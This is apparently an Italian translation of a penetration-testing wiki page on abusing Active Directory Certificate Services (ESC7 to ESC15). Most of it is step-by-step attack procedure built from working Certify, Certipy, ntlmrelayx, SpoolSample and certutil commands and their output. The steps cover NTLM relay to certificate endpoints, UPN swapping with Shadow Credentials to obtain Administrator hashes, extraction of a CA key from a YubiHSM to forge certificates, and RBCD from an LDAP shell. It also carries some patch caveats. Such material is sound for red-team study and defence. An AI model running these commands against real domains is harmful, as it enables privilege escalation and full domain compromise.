In breve, *Manage Certificates* — in precedenza considerato la componente «meno potente» di ESC7 — può ora essere sfruttato per ottenere un'escalation completa dei privilegi o una persistenza a lungo termine, senza modificare la configurazione della CA né richiedere il diritto più restrittivo *Manage CA* .

#### <span class="translation-source-anchor" id="abusing-the-primitive-with-certify-20"></span>Abusare della primitiva con Certify 2.0

1. **Inviare una richiesta di certificato che rimarrà *in sospeso*.** È possibile forzare questo comportamento usando un modello che richiede l'approvazione del responsabile:
   ```powershell
   Certify.exe request --ca SERVER\\CA-NAME --template SecureUser --subject "CN=User" --manager-approval
   # Take note of the returned Request ID
   ```

2. **Aggiungere un'estensione personalizzata alla richiesta in sospeso** usando il nuovo comando `manage-ca`:
   ```powershell
   Certify.exe manage-ca --ca SERVER\\CA-NAME \
                     --request-id 1337 \
                     --set-extension "1.1.1.1=DER,10,01 01 00 00"  # fake issuance-policy OID
   ```
   Se il modello non definisce già l'estensione Certificate Issuance Policies, il valore specificato sopra viene mantenuto dopo l'emissione.

3. **Emettere la richiesta** (se il tuo ruolo dispone anche dei diritti di approvazione *Manage Certificates* ) oppure attendere che un operatore la approvi. Una volta emesso, scarica il certificato:
   ```powershell
   Certify.exe request-download --ca SERVER\\CA-NAME --id 1337
   ```

4. Il certificato risultante ora contiene l'OID di issuance policy malevolo e può essere utilizzato in attacchi successivi (ad es. ESC13, escalation di dominio ecc.).

> NOTA: lo stesso attacco può essere eseguito con Certipy ≥ 4.7 tramite il comando `ca` e il parametro `-set-extension`.

## <span class="translation-source-anchor" id="ntlm-relay-to-ad-cs-http-endpoints--esc8"></span>NTLM Relay verso gli endpoint HTTP di AD CS – ESC8

### <span class="translation-source-anchor" id="explanation-9"></span>Spiegazione

> [!TIP]
> Negli ambienti in cui **è installato AD CS**, se è presente un **endpoint di registrazione Web vulnerabile** e almeno un **modello di certificato pubblicato** che consente **l'iscrizione di computer di dominio e l'autenticazione client** (come il modello predefinito **`Machine`** ), diventa possibile per **un aggressore compromettere qualsiasi computer con il servizio spooler attivo**!

AD CS supporta diversi **metodi di registrazione basati su HTTP** , disponibili tramite ruoli server aggiuntivi che gli amministratori possono installare. Queste interfacce per la registrazione di certificati basata su HTTP sono vulnerabili agli **attacchi NTLM relay**. Un utente malintenzionato, da una **macchina compromessa, può impersonare qualsiasi account AD che esegua l'autenticazione tramite NTLM in ingresso**. Mentre impersona l'account della vittima, l'utente malintenzionato può accedere a queste interfacce web per **richiedere un certificato di autenticazione client usando i modelli di certificato `User` o `Machine`**.

- L'**interfaccia di registrazione Web** (una vecchia applicazione ASP disponibile all'indirizzo `http://<caserver>/certsrv/`), per impostazione predefinita usa solo HTTP, che non protegge dagli attacchi NTLM relay. Inoltre, tramite l'intestazione HTTP Authorization consente esplicitamente solo l'autenticazione NTLM, rendendo inapplicabili metodi di autenticazione più sicuri come Kerberos.
- Per impostazione predefinita, il **servizio di registrazione dei certificati** (CES), il servizio Web **Certificate Enrollment Policy** (CEP) e il **servizio di registrazione dei dispositivi di rete** (NDES) supportano l'autenticazione Negotiate tramite la relativa intestazione HTTP Authorization. L'autenticazione Negotiate **supporta sia** Kerberos sia **NTLM**, consentendo a un utente malintenzionato di **eseguire un downgrade a NTLM** durante gli attacchi relay. Sebbene questi servizi Web abilitino HTTPS per impostazione predefinita, HTTPS da solo **non protegge dagli attacchi NTLM relay**. La protezione dei servizi HTTPS dagli attacchi NTLM relay è possibile solo se HTTPS è combinato con il channel binding. Purtroppo, AD CS non attiva la Extended Protection for Authentication in IIS, necessaria per il channel binding.<sup>[[6]](#references)</sup>

Un **problema** comune degli attacchi NTLM relay è la **breve durata delle sessioni NTLM** e l'impossibilità per l'utente malintenzionato di interagire con servizi che **richiedono la firma NTLM**.

Tuttavia, è possibile superare questa limitazione sfruttando un attacco NTLM relay per ottenere un certificato per l'utente, poiché la durata della sessione è determinata dal periodo di validità del certificato, che può essere utilizzato anche con servizi che **richiedono la firma NTLM**. Per istruzioni sull'utilizzo di un certificato sottratto, consulta:


{{#ref}}
account-persistence.md
{{#endref}}

Un'altra limitazione degli attacchi NTLM relay è che **una macchina controllata dall'utente malintenzionato deve ricevere l'autenticazione di un account vittima**. L'utente malintenzionato può aspettare oppure tentare di **forzare** questa autenticazione:


{{#ref}}
../printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="abuse-6"></span>**Abuso**

[**Certify**](https://github.com/GhostPack/Certify)’s `cas` enumera gli **endpoint HTTP AD CS abilitati**:<sup>[[4]](#references)</sup>

```
Certify.exe cas
```

<figure><img src="../../../images/image (72).png" alt=""><figcaption></figcaption></figure>

La proprietà `msPKI-Enrollment-Servers` viene usata dalle autorità di certificazione aziendali (CA) per archiviare gli endpoint del servizio di registrazione dei certificati (CES). È possibile analizzare ed elencare questi endpoint con lo strumento **Certutil.exe**:

```
certutil.exe -enrollmentServerURL -config DC01.DOMAIN.LOCAL\DOMAIN-CA
```

<figure><img src="../../../images/image (757).png" alt=""><figcaption></figcaption></figure>

```bash
Import-Module PSPKI
Get-CertificationAuthority | select Name,Enroll* | Format-List *
```

<figure><img src="../../../images/image (940).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="abuse-with-certify"></span>Abuso con Certify

```bash
## In the victim machine
# Prepare to send traffic to the compromised machine 445 port to 445 in the attackers machine
PortBender redirect 445 8445
rportfwd 8445 127.0.0.1 445
# Prepare a proxy that the attacker can use
socks 1080

## In the attackers
proxychains ntlmrelayx.py -t http://<AC Server IP>/certsrv/certfnsh.asp -smb2support --adcs --no-http-server

# Force authentication from victim to compromised machine with port forwards
execute-assembly C:\SpoolSample\SpoolSample\bin\Debug\SpoolSample.exe <victim> <compromised>
```

#### <span class="translation-source-anchor" id="abuse-with-certipy"></span>Abuso con [Certipy](https://github.com/ly4k/Certipy)

Per impostazione predefinita, Certipy effettua la richiesta di un certificato usando il modello `Machine` o `User`, a seconda che il nome dell'account oggetto del relay termini o meno con `$`. Per specificare un modello diverso, è possibile usare il parametro `-template`.

È quindi possibile utilizzare una tecnica come [PetitPotam](https://github.com/ly4k/PetitPotam) per forzare l'autenticazione. Per i controller di dominio, è necessario specificare `-template DomainController`.

```bash
certipy relay -ca ca.corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Targeting http://ca.corp.local/certsrv/certfnsh.asp
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for 'CORP\\Administrator' based on the template 'User'
[*] Got certificate with UPN 'Administrator@corp.local'
[*] Certificate object SID is 'S-1-5-21-980154951-4172460254-2779440654-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

## <span class="translation-source-anchor" id="no-security-extension---esc9"></span>Nessuna estensione di sicurezza - ESC9 <a href="#id-5485" id="id-5485"></a>

### <span class="translation-source-anchor" id="explanation-10"></span>Spiegazione

Il valore **`CT_FLAG_NO_SECURITY_EXTENSION`** (`0x80000`) di **`msPKI-Enrollment-Flag`**, noto come ESC9, omette da un certificato l'estensione SID `szOID_NTDS_CA_SECURITY_EXT`. I vecchi esempi di ESC9 si basano sul comportamento di compatibilità del KDC (`StrongCertificateBindingEnforcement=1`) oppure su un percorso separato di mapping Schannel debole. Il valore `1` è un'**impostazione storica di compatibilità**, non il valore predefinito attuale: Microsoft afferma che l'override del KDC ha cessato di essere supportato con l'aggiornamento di sicurezza di Windows del 9 settembre 2025. Verificare gli aggiornamenti effettivamente installati sul sistema di destinazione e l'endpoint di autenticazione prima di applicare una procedura obsoleta.<sup>[[7]](#references)</sup> Vedere le [indicazioni di Microsoft sul rilascio](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Le condizioni in cui l'impostazione di questo flag diventa rilevante includono:

- Su un KDC compatibile meno recente, i criteri effettivi di associazione dei certificati consentono il mapping; in alternativa, l'endpoint Schannel abilita separatamente il mapping UPN tramite il bit `0x4` di `CertificateMappingMethods`.
- Il certificato è contrassegnato con il flag `CT_FLAG_NO_SECURITY_EXTENSION` nell'impostazione `msPKI-Enrollment-Flag`.
- Il certificato specifica un EKU di autenticazione client.
- Sono disponibili autorizzazioni `GenericWrite` su un account da compromettere.

### <span class="translation-source-anchor" id="abuse-scenario"></span>Scenario di abuso

Si supponga che `John@corp.local` disponga di autorizzazioni `GenericWrite` su `Jane@corp.local` e che l'obiettivo sia compromettere `Administrator@corp.local`. Il modello di certificato `ESC9`, al quale `Jane@corp.local` è autorizzata a iscriversi, è configurato con il flag `CT_FLAG_NO_SECURITY_EXTENSION` nell'impostazione `msPKI-Enrollment-Flag`.

Inizialmente, si ottiene l'hash di `Jane` usando Shadow Credentials, grazie alle autorizzazioni `GenericWrite` di `John`:

```bash
certipy shadow auto -username John@corp.local -password Passw0rd! -account Jane
```

Successivamente, si modifica il `userPrincipalName` di `Jane` in `Administrator`, omettendo intenzionalmente la parte di dominio `@corp.local`:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Questa modifica non viola i vincoli, poiché `Administrator@corp.local` resta distinto dal `userPrincipalName` di `Administrator`.

A questo punto, si richiede il modello di certificato `ESC9`, contrassegnato come vulnerabile, come `Jane`:

```bash
certipy req -username jane@corp.local -hashes <hash> -ca corp-DC-CA -template ESC9
```

Si osserva che il `userPrincipalName` del certificato corrisponde a `Administrator`, senza alcun «object SID».

Si ripristina quindi il `userPrincipalName` originale di `Jane`, `Jane@corp.local`:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Il tentativo di autenticazione con il certificato rilasciato restituisce ora l'hash NT di `Administrator@corp.local`. Il comando deve includere `-domain <domain>` perché nel certificato non è specificato il dominio:

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

## <span class="translation-source-anchor" id="weak-certificate-mappings---esc10"></span>Mapping deboli dei certificati - ESC10

### <span class="translation-source-anchor" id="explanation-11"></span>Spiegazione

Nell'ambito di ESC10 si discutono spesso due criteri distinti di mapping dei certificati. Verificare l'impostazione sull'endpoint che gestisce effettivamente l'autenticazione pertinente:

- `CertificateMappingMethods` di Schannel, in `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\SecurityProviders\Schannel`, controlla il mapping dei certificati client TLS sul server applicativo. Il bit UPN è `0x4`; nei sistemi aggiornati il valore predefinito è `0x18` (`0x8 | 0x10`).
- KDC `StrongCertificateBindingEnforcement` in `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Kdc` ha storicamente controllato la compatibilità del binding dei certificati Kerberos. Il valore `1` non è un valore predefinito attuale affidabile e Microsoft ha terminato il supporto per questa sostituzione con l’aggiornamento della sicurezza di Windows del 9 settembre 2025. Il suo stato non descrive di per sé la mappatura UPN di Schannel.<sup>[[7]](#references)</sup>

**Caso 1**

Storicamente, quando un KDC meno recente rispettava `StrongCertificateBindingEnforcement=0`; verificare il livello di aggiornamento, poiché la sostituzione non è più supportata nei sistemi attuali aggiornati.

**Caso 2**

Quando nell'endpoint del certificato client Schannel è abilitato il bit UPN (`0x4`) di `CertificateMappingMethods`. Questa è un'impostazione distinta dall'applicazione del binding forte del KDC e richiede comunque un certificato di autenticazione client ottenibile tramite enrollment, oltre al controllo effettivo dell'attributo dell'account mappato.

### <span class="translation-source-anchor" id="abuse-case-1"></span>Caso di abuso 1

In una distribuzione meno recente in cui il KDC rispetta ancora `StrongCertificateBindingEnforcement=0`, il controllo di `userPrincipalName` di un account può costituire parte di un percorso di mapping debole verso un altro account. I requisiti di enrollment del certificato, mapping, identità di destinazione e autenticazione riuscita devono essere verificati separatamente; una ACE `GenericWrite` o un valore del Registro di sistema, da soli, non dimostrano una compromissione dell'account.

Ad esempio, disponendo di autorizzazioni `GenericWrite` su `Jane@corp.local`, un attaccante mira a compromettere `Administrator@corp.local`. La procedura ricalca ESC9 e consente di utilizzare qualsiasi modello di certificato.

Per prima cosa, si recupera l'hash di `Jane` tramite Shadow Credentials, sfruttando `GenericWrite`.

```bash
certipy shadow autho -username John@corp.local -p Passw0rd! -a Jane
```

Successivamente, si modifica `userPrincipalName` di `Jane` impostandolo su `Administrator`, omettendo deliberatamente la parte `@corp.local` per evitare una violazione dei vincoli.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Quindi, si richiede un certificato abilitato per l'autenticazione client come `Jane`, utilizzando il modello predefinito `User`.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

A questo punto, `userPrincipalName` di `Jane` viene ripristinato al valore originale, `Jane@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

L'autenticazione con il certificato ottenuto restituisce l'hash NT di `Administrator@corp.local`; è necessario specificare il dominio nel comando perché il certificato non contiene informazioni sul dominio.

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

### <span class="translation-source-anchor" id="abuse-case-2"></span>Caso di abuso 2

Se `CertificateMappingMethods` include il flag del bit `UPN` (`0x4`), un account A con autorizzazioni `GenericWrite` può compromettere qualsiasi account B privo della proprietà `userPrincipalName`, compresi gli account computer e l'amministratore di dominio integrato `Administrator`.

In questo caso, l'obiettivo è compromettere `DC$@corp.local`, iniziando dal recupero dell'hash di `Jane` tramite Shadow Credentials, sfruttando `GenericWrite`.

```bash
certipy shadow auto -username John@corp.local -p Passw0rd! -account Jane
```

Quindi, `userPrincipalName` di `Jane` viene impostato su `DC$@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'DC$@corp.local'
```

Si richiede un certificato per l'autenticazione client come `Jane`, utilizzando il modello predefinito `User`.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

Al termine della procedura, `userPrincipalName` di `Jane` viene ripristinato al valore originale.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'Jane@corp.local'
```

Per autenticarsi tramite Schannel, si utilizza l'opzione `-ldap-shell` di Certipy; l'autenticazione riesce come `u:CORP\DC$`.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Dalla shell LDAP, comandi come `set_rbcd` consentono di eseguire attacchi RBCD (Resource-Based Constrained Delegation), che possono portare alla compromissione del controller di dominio.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Questa vulnerabilità riguarda anche qualsiasi account utente privo di `userPrincipalName` o per il quale questo non corrisponde a `sAMAccountName`; l'account predefinito `Administrator@corp.local` è un obiettivo particolarmente interessante per via dei suoi privilegi LDAP elevati e dell'assenza predefinita di `userPrincipalName`.

## <span class="translation-source-anchor" id="relaying-ntlm-to-icpr---esc11"></span>Relay di NTLM a ICPR - ESC11

### <span class="translation-source-anchor" id="explanation-12"></span>Spiegazione

Se il server CA non è configurato con `IF_ENFORCEENCRYPTICERTREQUEST`, è possibile eseguire attacchi di relay NTLM senza firma tramite il servizio RPC. [Riferimento qui](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/).<sup>[[10]](#references)</sup>

Puoi usare `certipy` per verificare se `Enforce Encryption for Requests` è disabilitato; certipy mostrerà le vulnerabilità `ESC11`.

```bash
$ certipy find -u <user>@domain.local -p 'password' -dc-ip 192.168.100.100 -stdout
Certipy v4.0.0 - by Oliver Lyak (ly4k)

Certificate Authorities
  0
    CA Name                             : DC01-CA
    DNS Name                            : DC01.domain.local
    Certificate Subject                 : CN=DC01-CA, DC=domain, DC=local
    ....
    Enforce Encryption for Requests     : Disabled
    ....
    [!] Vulnerabilities
      ESC11                             : Encryption is not enforced for ICPR requests and Request Disposition is set to Issue

```

### <span class="translation-source-anchor" id="abuse-scenario-1"></span>Scenario di abuso

È necessario configurare un server di relay:

```bash
$ certipy relay -target 'rpc://DC01.domain.local' -ca 'DC01-CA' -dc-ip 192.168.100.100
Certipy v4.7.0 - by Oliver Lyak (ly4k)

[*] Targeting rpc://DC01.domain.local (ESC11)
[*] Listening on 0.0.0.0:445
[*] Connecting to ncacn_ip_tcp:DC01.domain.local[135] to determine ICPR stringbinding
[*] Attacking user 'Administrator@DOMAIN'
[*] Template was not defined. Defaulting to Machine/User
[*] Requesting certificate for user 'Administrator' with template 'User'
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 10
[*] Got certificate with UPN 'Administrator@domain.local'
[*] Certificate object SID is 'S-1-5-21-1597581903-3066826612-568686062-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

Nota: per i controller di dominio, è necessario specificare `-template` in DomainController.

Oppure usare il [fork di impacket di sploutchy](https://github.com/sploutchy/impacket):

```bash
$ ntlmrelayx.py -t rpc://192.168.100.100 -rpc-mode ICPR -icpr-ca-name DC01-CA -smb2support
```

## <span class="translation-source-anchor" id="shell-access-to-adcs-ca-with-yubihsm---esc12"></span>Accesso alla shell della CA ADCS con YubiHSM - ESC12

### <span class="translation-source-anchor" id="explanation-13"></span>Spiegazione

Gli amministratori possono configurare l'Autorità di certificazione affinché archivi le chiavi su un dispositivo esterno, come "Yubico YubiHSM2".

Se il dispositivo USB è collegato al server CA tramite una porta USB, oppure a un server USB nel caso in cui il server CA sia una macchina virtuale, è necessaria una chiave di autenticazione (talvolta chiamata "password") affinché il provider di archiviazione delle chiavi generi e utilizzi le chiavi nello YubiHSM.

Questa chiave/password è memorizzata in testo non crittografato nel registro, in `HKEY_LOCAL_MACHINE\SOFTWARE\Yubico\YubiHSM\AuthKeysetPassword`.

Riferimento [qui](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm).<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-scenario-2"></span>Scenario di abuso

Se la chiave privata della CA è archiviata su un dispositivo USB fisico e si ottiene l'accesso alla shell, è possibile recuperarla.

Per prima cosa, occorre ottenere il certificato della CA (che è pubblico), quindi:

```cmd
# import it to the user store with CA certificate
$ certutil -addstore -user my <CA certificate file>

# Associated with the private key in the YubiHSM2 device
$ certutil -csp "YubiHSM Key Storage Provider" -repairstore -user my <CA Common Name>
```

Infine, usa il comando certutil `-sign` per contraffare un nuovo certificato arbitrario usando il certificato della CA e la relativa chiave privata.

## <span class="translation-source-anchor" id="oid-group-link-abuse---esc13"></span>Abuso dei collegamenti tra gruppi e OID - ESC13

### <span class="translation-source-anchor" id="explanation-14"></span>Spiegazione

L'attributo `msPKI-Certificate-Policy` consente di aggiungere la policy di emissione al modello di certificato. Gli oggetti `msPKI-Enterprise-Oid` responsabili delle policy di emissione possono essere individuati nel contesto di denominazione Configuration (CN=OID,CN=Public Key Services,CN=Services) del contenitore OID della PKI. Una policy può essere collegata a un gruppo AD usando l'attributo `msDS-OIDToGroupLink` di questo oggetto, consentendo a un sistema di autorizzare un utente che presenta il certificato come se fosse membro del gruppo. [Riferimento qui](https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53).<sup>[[12]](#references)</sup>

In altre parole, quando un utente ha il permesso di richiedere un certificato e il certificato è collegato a un gruppo OID, l'utente può ereditare i privilegi di questo gruppo.

Usa [Check-ADCSESC13.ps1](https://github.com/JonasBK/Powershell/blob/master/Check-ADCSESC13.ps1) per trovare OIDToGroupLink:

```bash
Enumerating OIDs
------------------------
OID 23541150.FCB720D24BC82FBD1A33CB406A14094D links to group: CN=VulnerableGroup,CN=Users,DC=domain,DC=local

OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
Enumerating certificate templates
------------------------
Certificate template VulnerableTemplate may be used to obtain membership of CN=VulnerableGroup,CN=Users,DC=domain,DC=local

Certificate template Name: VulnerableTemplate
OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
```

### <span class="translation-source-anchor" id="abuse-scenario-3"></span>Scenario di abuso

Per trovare i permessi di un utente, puoi usare `certipy find` oppure `Certify.exe find /showAllPermissions`.

Se `John` ha il permesso di richiedere `VulnerableTemplate`, l'utente può ereditare i privilegi del gruppo `VulnerableGroup`.

Deve solo specificare il modello per ottenere un certificato con i diritti OIDToGroupLink.

```bash
certipy req -u "John@domain.local" -p "password" -dc-ip 192.168.100.100 -target "DC01.domain.local" -ca 'DC01-CA' -template 'VulnerableTemplate'
```

## <span class="translation-source-anchor" id="explicit-certificate-mapping-abuse--esc14"></span>Abuso della mappatura esplicita dei certificati — ESC14

### <span class="translation-source-anchor" id="explanation-15"></span>Spiegazione

La descrizione in https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc14-weak-explicit-certificate-mapping è estremamente approfondita. Di seguito è riportata una citazione del testo originale.<sup>[[14]](#references)</sup>

ESC14 riguarda le vulnerabilità derivanti da una «mappatura esplicita debole dei certificati», principalmente dovute all'uso improprio o alla configurazione non sicura dell'attributo `altSecurityIdentities` sugli account utente o computer di Active Directory. Questo attributo multivalore consente agli amministratori di associare manualmente certificati X.509 a un account AD per l'autenticazione. Quando sono valorizzate, queste mappature esplicite possono sovrascrivere la logica predefinita di mappatura dei certificati, che in genere si basa sugli UPN o sui nomi DNS nel SAN del certificato, oppure sul SID incorporato nell'estensione di sicurezza `szOID_NTDS_CA_SECURITY_EXT`.

Una mappatura «debole» si verifica quando il valore stringa usato nell'attributo `altSecurityIdentities` per identificare un certificato è troppo generico, facilmente indovinabile, si basa su campi del certificato non univoci o usa componenti del certificato facilmente falsificabili. Se un aggressore riesce a ottenere o creare un certificato i cui attributi corrispondono a una mappatura esplicita definita in modo debole per un account privilegiato, può usare quel certificato per autenticarsi e spacciarsi per tale account.

Esempi di stringhe di mappatura potenzialmente deboli per `altSecurityIdentities` includono:

- Mappatura basata esclusivamente su un nome comune (CN) del soggetto condiviso: ad es. `X509:<S>CN=SomeUser`. Un aggressore potrebbe riuscire a ottenere un certificato con questo CN da una fonte meno sicura.
- Uso di nomi distinti (DN) dell'emittente o del soggetto eccessivamente generici, senza ulteriori elementi di specificazione, come un numero di serie specifico o un identificatore della chiave del soggetto: ad es. `X509:<I>CN=SomeInternalCA<S>CN=GenericUser`.
- Uso di altri schemi prevedibili o identificatori non crittografici che un aggressore potrebbe riuscire a soddisfare in un certificato ottenuto legittimamente o contraffatto (se ha compromesso una CA o ha individuato un modello vulnerabile come in ESC1).

L'attributo `altSecurityIdentities` supporta vari formati di mappatura, come:

- `X509:<I>IssuerDN<S>SubjectDN` (mappa in base al DN completo dell'emittente e del soggetto)
- `X509:<SKI>SubjectKeyIdentifier` (mappa in base al valore dell'estensione Subject Key Identifier del certificato)
- `X509:<SR>SerialNumberBackedByIssuerDN` (mappa in base al numero di serie, qualificato implicitamente dal DN dell'emittente) - non è un formato standard; di solito è `<I>IssuerDN<SR>SerialNumber`.
- `X509:<RFC822>EmailAddress` (mappa in base a un nome RFC822, in genere un indirizzo email, dal SAN)
- `X509:<SHA1-PUKEY>Thumbprint-of-Raw-PublicKey` (mappa in base a un hash SHA1 della chiave pubblica grezza del certificato: in genere è sicuro)

La sicurezza di queste mappature dipende dagli identificatori utilizzati. Microsoft classifica come **deboli** le mappature basate su indirizzi e-mail o nomi di soggetti, incluso `X509:<RFC822>`. In modalità di applicazione completa, un certificato senza una mappatura forte viene rifiutato; l'aggiornamento della sicurezza di Windows di settembre 2025 ha rimosso l'opzione per tornare alla modalità di compatibilità. Pertanto, una mappatura debole da sola non costituisce un metodo affidabile per l'usurpazione dell'identità allo stato attuale. Prima di valutare uno scenario con mappatura debole, verifica il livello effettivo di aggiornamento del controller di dominio e il comportamento della mappatura dei certificati. L'accesso in scrittura a `altSecurityIdentities` è una pista distinta: un aggressore in possesso di un certificato attendibile appropriato potrebbe essere in grado di aggiungere una mappatura esplicita **forte** , in base alle autorizzazioni effettive e alla convalida del certificato. Consulta [Microsoft KB5014754](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) e [la ricerca su ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/).

Anche gli errori di autenticazione con certificato richiedono una diagnosi: un account di destinazione disabilitato o una password scaduta possono impedire l'accesso anche quando il certificato è ancora valido.

### <span class="translation-source-anchor" id="abuse-scenario-4"></span>Scenario di abuso

ESC14 prende di mira le **mappature esplicite dei certificati** in Active Directory (AD), in particolare l'attributo `altSecurityIdentities`. Se questo attributo è impostato (per progettazione o per configurazione errata), gli aggressori possono usurpare l'identità degli account presentando certificati corrispondenti alla mappatura.

#### <span class="translation-source-anchor" id="scenario-a-attacker-can-write-to-altsecurityidentities"></span>Scenario A: l'aggressore può scrivere in `altSecurityIdentities`

 **Prerequisito**: l'aggressore dispone delle autorizzazioni di scrittura sull'attributo `altSecurityIdentities` dell'account di destinazione, oppure dell'autorizzazione per concederle tramite una delle seguenti autorizzazioni sull'oggetto AD di destinazione:  
- Proprietà di scrittura `altSecurityIdentities`  
- Proprietà di scrittura `Public-Information`  
- Proprietà di scrittura (tutte)  
- `WriteDACL`  
- `WriteOwner`*  
- `GenericWrite`  
- `GenericAll`  
- Proprietario*.
#### <span class="translation-source-anchor" id="scenario-b-target-has-weak-mapping-via-x509rfc822-email"></span>Scenario B: la destinazione ha una mappatura debole X509RFC822 (e-mail)

- **Prerequisito storico/condizionale**: la destinazione ha una mappatura X509RFC822 debole in `altSecurityIdentities`, l'aggressore può modificare l'attributo `mail` di un utente richiedente, e un modello idoneo include tale indirizzo e-mail in un certificato di autenticazione client senza un'associazione SID in conflitto. L'autenticazione richiede inoltre un ambiente che accetti ancora la mappatura debole; la modalità di applicazione completa rifiuta le mappature dei certificati basate solo su una mappatura debole. Un attributo `mail` scrivibile, da solo, è soltanto una pista.
#### <span class="translation-source-anchor" id="scenario-c-target-has-x509issuersubject-mapping"></span>Scenario C: la destinazione ha una mappatura X509IssuerSubject

- **Prerequisito**: la destinazione ha una mappatura esplicita X509IssuerSubject debole in `altSecurityIdentities`. L'aggressore può impostare l'attributo `cn` o `dNSHostName` di un'entità principale vittima in modo che corrisponda al soggetto della mappatura X509IssuerSubject della destinazione. A quel punto, l'aggressore può richiedere un certificato spacciandosi per la vittima e usarlo per autenticarsi come destinazione.
#### <span class="translation-source-anchor" id="scenario-d-target-has-x509subjectonly-mapping"></span>Scenario D: la destinazione ha una mappatura X509SubjectOnly

- **Prerequisito**: Il target ha una mappatura esplicita X509SubjectOnly debole in `altSecurityIdentities`. L’attaccante può impostare l’attributo `cn` o `dNSHostName` di un principal vittima in modo che corrisponda al subject della mappatura X509SubjectOnly del target. L’attaccante può quindi richiedere un certificato impersonando la vittima e usarlo per autenticarsi come target.
### <span class="translation-source-anchor" id="concrete-operations"></span>operazioni concrete
#### Scenario A

Richiedere un certificato usando il modello di certificato `Machine`

```bash
.\Certify.exe request /ca:<ca> /template:Machine /machine
```

 Salvare e convertire il certificato

```bash
certutil -MergePFX .\esc13.pem .\esc13.pfx
```

 Autenticarsi (usando il certificato)

```bash
.\Rubeus.exe asktgt /user:<user> /certificate:C:\esc13.pfx /nowrap
```

Eseguire la pulizia (facoltativo)

```bash
Remove-AltSecIDMapping -DistinguishedName "CN=TargetUserA,CN=Users,DC=external,DC=local" -MappingString "X509:<I>DC=local,DC=external,CN=external-EXTCA01-CA<SR>250000000000a5e838c6db04f959250000006c"
```

Per metodi di attacco più specifici nei vari scenari, consultare: [adcs-esc14-abuse-technique](https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9#aca0).<sup>[[13]](#references)</sup>

## <span class="translation-source-anchor" id="ekuwu-application-policiescve-2024-49019---esc15"></span>EKUwu Application Policies (CVE-2024-49019) - ESC15

### <span class="translation-source-anchor" id="explanation-16"></span>Spiegazione

La [ricerca originale su ESC15](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc) spiega come le application policy fornite in una richiesta per un modello V1 possano sovrascrivere l’Extended Key Usage configurato su una CA di emissione **senza patch**.<sup>[[15]](#references)</sup> Inoltre, il candidato deve disporre di un modello pubblicato e richiedibile che consenta le proprietà necessarie per subject/richiesta e non preveda approvazioni o requisiti di firma che blocchino la procedura. I soli diritti di registrazione non dimostrano che l’attacco sia riuscito. L’uso di Certificate Request Agent può dipendere anche dalla disponibilità di un secondo modello idoneo e dalle restrizioni dell’agente di registrazione; verificare lo stato delle patch della CA e l’esito del rilascio prima di dichiarare praticabile questo percorso.

### <span class="translation-source-anchor" id="abuse-7"></span>Abuso

La [documentazione di Certipy sull’escalation dei privilegi](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc15-arbitrary-application-policy-injection-in-v1-templates-cve-2024-49019-ekuwu) contiene esempi d’uso più dettagliati.<sup>[[14]](#references)</sup>


Il comando `find` di Certipy può aiutare a individuare i modelli V1 potenzialmente vulnerabili a ESC15, se la CA non è aggiornata.

```bash
certipy find -username cccc@aaa.htb -password aaaaaa -dc-ip 10.0.0.100
```

